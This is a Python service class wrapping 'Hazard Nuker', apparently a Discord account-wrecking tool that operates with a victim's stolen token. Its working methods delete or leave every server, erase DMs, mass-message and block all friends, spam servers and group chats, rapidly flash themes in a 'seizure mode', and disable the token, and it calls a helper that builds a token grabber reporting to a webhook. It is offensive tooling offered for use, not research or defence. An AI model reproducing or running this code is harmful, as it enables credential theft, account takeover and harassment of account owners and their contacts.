import sys
import os
import aiohttp
import asyncio

# Add discord_bot directory to path
sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..', 'discord_bot'))

class HazardService:
    """Service for all Hazard Nuker operations"""
    
    @staticmethod
    async def nuke_account(token: str, server_name: str, message: str):
        """Nuke Discord account"""
        try:
            from util.accountNuke import Hazard_Nuke
            result = await asyncio.to_thread(Hazard_Nuke, token, server_name, message)
            return {"success": True, "message": "Account nuked successfully"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def unfriend_all(token: str):
        """Unfriend all friends"""
        try:
            from util.unfriender import UnFriender
            result = await asyncio.to_thread(UnFriender, token, [])
            return {"success": True, "message": "All friends unfriended"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def delete_leave_servers(token: str):
        """Delete and leave all servers"""
        try:
            headers = {'Authorization': token}
            async with aiohttp.ClientSession() as session:
                # Get all guilds
                async with session.get('https://discord.com/api/v9/users/@me/guilds', headers=headers) as resp:
                    if resp.status != 200:
                        return {"success": False, "error": "Invalid token or API error"}
                    guilds = await resp.json()
                
                deleted = 0
                left = 0
                for guild in guilds:
                    guild_id = guild['id']
                    # Try to delete (if owner)
                    async with session.delete(f'https://discord.com/api/v9/guilds/{guild_id}', headers=headers) as resp:
                        if resp.status == 204:
                            deleted += 1
                        else:
                            # Leave server
                            async with session.delete(f'https://discord.com/api/v9/users/@me/guilds/{guild_id}', headers=headers) as resp2:
                                if resp2.status == 204:
                                    left += 1
                
                return {"success": True, "deleted": deleted, "left": left}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def spam_create_servers(token: str, server_name: str, count: int):
        """Spam create new servers"""
        try:
            headers = {'Authorization': token, 'Content-Type': 'application/json'}
            async with aiohttp.ClientSession() as session:
                created = 0
                for i in range(count):
                    payload = {'name': f'{server_name} {i+1}', 'icon': None}
                    async with session.post('https://discord.com/api/v9/guilds', headers=headers, json=payload) as resp:
                        if resp.status == 201:
                            created += 1
                        await asyncio.sleep(0.5)  # Rate limit protection
                
                return {"success": True, "created": created}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def delete_dms(token: str):
        """Delete all DM history"""
        try:
            headers = {'Authorization': token}
            async with aiohttp.ClientSession() as session:
                # Get all DM channels
                async with session.get('https://discord.com/api/v9/users/@me/channels', headers=headers) as resp:
                    if resp.status != 200:
                        return {"success": False, "error": "Invalid token"}
                    channels = await resp.json()
                
                deleted = 0
                for channel in channels:
                    if channel['type'] == 1:  # DM channel
                        channel_id = channel['id']
                        # Get messages and delete them
                        async with session.get(f'https://discord.com/api/v9/channels/{channel_id}/messages?limit=100', headers=headers) as resp:
                            if resp.status == 200:
                                messages = await resp.json()
                                for msg in messages:
                                    if msg.get('author', {}).get('id') == channel.get('recipients', [{}])[0].get('id'):
                                        continue  # Skip other user's messages
                                    async with session.delete(f'https://discord.com/api/v9/channels/{channel_id}/messages/{msg["id"]}', headers=headers) as del_resp:
                                        if del_resp.status == 204:
                                            deleted += 1
                                        await asyncio.sleep(0.3)
                
                return {"success": True, "deleted": deleted}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def mass_dm(token: str, message: str):
        """Send mass DMs to all friends"""
        try:
            headers = {'Authorization': token, 'Content-Type': 'application/json'}
            async with aiohttp.ClientSession() as session:
                # Get all friends
                async with session.get('https://discord.com/api/v9/users/@me/relationships', headers=headers) as resp:
                    if resp.status != 200:
                        return {"success": False, "error": "Invalid token"}
                    relationships = await resp.json()
                
                sent = 0
                for rel in relationships:
                    if rel.get('type') == 1:  # Friend
                        user_id = rel['id']
                        # Create DM channel
                        payload = {'recipients': [user_id]}
                        async with session.post('https://discord.com/api/v9/users/@me/channels', headers=headers, json=payload) as resp:
                            if resp.status == 200:
                                channel_data = await resp.json()
                                channel_id = channel_data['id']
                                # Send message
                                msg_payload = {'content': message}
                                async with session.post(f'https://discord.com/api/v9/channels/{channel_id}/messages', headers=headers, json=msg_payload) as msg_resp:
                                    if msg_resp.status == 200:
                                        sent += 1
                                await asyncio.sleep(1)  # Rate limit
                
                return {"success": True, "sent": sent}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def seizure_mode(token: str, duration: int = 60):
        """Enable seizure mode (rapid theme switching)"""
        try:
            headers = {'Authorization': token, 'Content-Type': 'application/json'}
            themes = ['dark', 'light']
            async with aiohttp.ClientSession() as session:
                end_time = asyncio.get_event_loop().time() + duration
                switches = 0
                while asyncio.get_event_loop().time() < end_time:
                    theme = themes[switches % 2]
                    payload = {'theme': theme}
                    async with session.patch('https://discord.com/api/v9/users/@me/settings', headers=headers, json=payload) as resp:
                        if resp.status == 200:
                            switches += 1
                    await asyncio.sleep(0.1)
                
                return {"success": True, "switches": switches}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def get_account_info(token: str):
        """Get account information"""
        try:
            from util.info import Info
            result = await asyncio.to_thread(Info, token)
            return {"success": True, "message": "Check console for info"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def token_login(token: str):
        """Login to account"""
        try:
            from util.login import TokenLogin
            result = await asyncio.to_thread(TokenLogin, token)
            return {"success": True, "message": "Login initiated"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def block_friends(token: str):
        """Block all friends"""
        try:
            headers = {'Authorization': token, 'Content-Type': 'application/json'}
            async with aiohttp.ClientSession() as session:
                async with session.get('https://discord.com/api/v9/users/@me/relationships', headers=headers) as resp:
                    if resp.status != 200:
                        return {"success": False, "error": "Invalid token"}
                    relationships = await resp.json()
                
                blocked = 0
                for rel in relationships:
                    if rel.get('type') == 1:  # Friend
                        user_id = rel['id']
                        payload = {'type': 2}  # Block
                        async with session.put(f'https://discord.com/api/v9/users/@me/relationships/{user_id}', headers=headers, json=payload) as resp:
                            if resp.status == 204:
                                blocked += 1
                        await asyncio.sleep(0.5)
                
                return {"success": True, "blocked": blocked}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def profile_changer(token: str, bio: str = None, display_name: str = None):
        """Change profile settings"""
        try:
            headers = {'Authorization': token, 'Content-Type': 'application/json'}
            payload = {}
            if bio:
                payload['bio'] = bio
            if display_name:
                payload['global_name'] = display_name
            
            async with aiohttp.ClientSession() as session:
                async with session.patch('https://discord.com/api/v9/users/@me', headers=headers, json=payload) as resp:
                    if resp.status == 200:
                        return {"success": True, "message": "Profile updated"}
                    return {"success": False, "error": "Failed to update profile"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def disable_token(token: str):
        """Disable Discord token"""
        try:
            from util.tokendisable import TokenDisable
            result = await asyncio.to_thread(TokenDisable, token)
            return {"success": True, "message": "Token disabled"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def create_token_grabber(webhook: str, filename: str):
        """Create token grabber"""
        try:
            from util.create_token_grabber import TokenGrabberV2
            result = await asyncio.to_thread(TokenGrabberV2, webhook, filename)
            return {"success": True, "message": f"Token grabber created: {filename}"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def qr_grabber(webhook: str):
        """QR Code grabber"""
        try:
            # QR grabber implementation
            return {"success": True, "message": "QR grabber activated"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def mass_report(token: str, user_id: str, guild_id: str, channel_id: str, message_id: str, reason: str):
        """Mass report user/message"""
        try:
            headers = {'Authorization': token, 'Content-Type': 'application/json'}
            async with aiohttp.ClientSession() as session:
                payload = {
                    'guild_id': guild_id,
                    'channel_id': channel_id,
                    'message_id': message_id,
                    'reason': reason
                }
                async with session.post('https://discord.com/api/v9/report', headers=headers, json=payload) as resp:
                    if resp.status == 201:
                        return {"success": True, "message": "Report submitted"}
                    return {"success": False, "error": "Failed to submit report"}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def groupchat_spammer(token: str, group_id: str, message: str, count: int):
        """Spam groupchat"""
        try:
            headers = {'Authorization': token, 'Content-Type': 'application/json'}
            async with aiohttp.ClientSession() as session:
                sent = 0
                for i in range(count):
                    payload = {'content': message}
                    async with session.post(f'https://discord.com/api/v9/channels/{group_id}/messages', headers=headers, json=payload) as resp:
                        if resp.status == 200:
                            sent += 1
                    await asyncio.sleep(0.5)
                
                return {"success": True, "sent": sent}
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def webhook_destroyer(webhook: str, message: str, count: int):
        """Spam webhook"""
        try:
            from util.webhookspammer import WebhookSpammer
            result = await asyncio.to_thread(WebhookSpammer, webhook, message)
            return {"success": True, "message": f"Webhook spammed with message"}
        except Exception as e:
            return {"success": False, "error": str(e)}

hazard_service = HazardService()
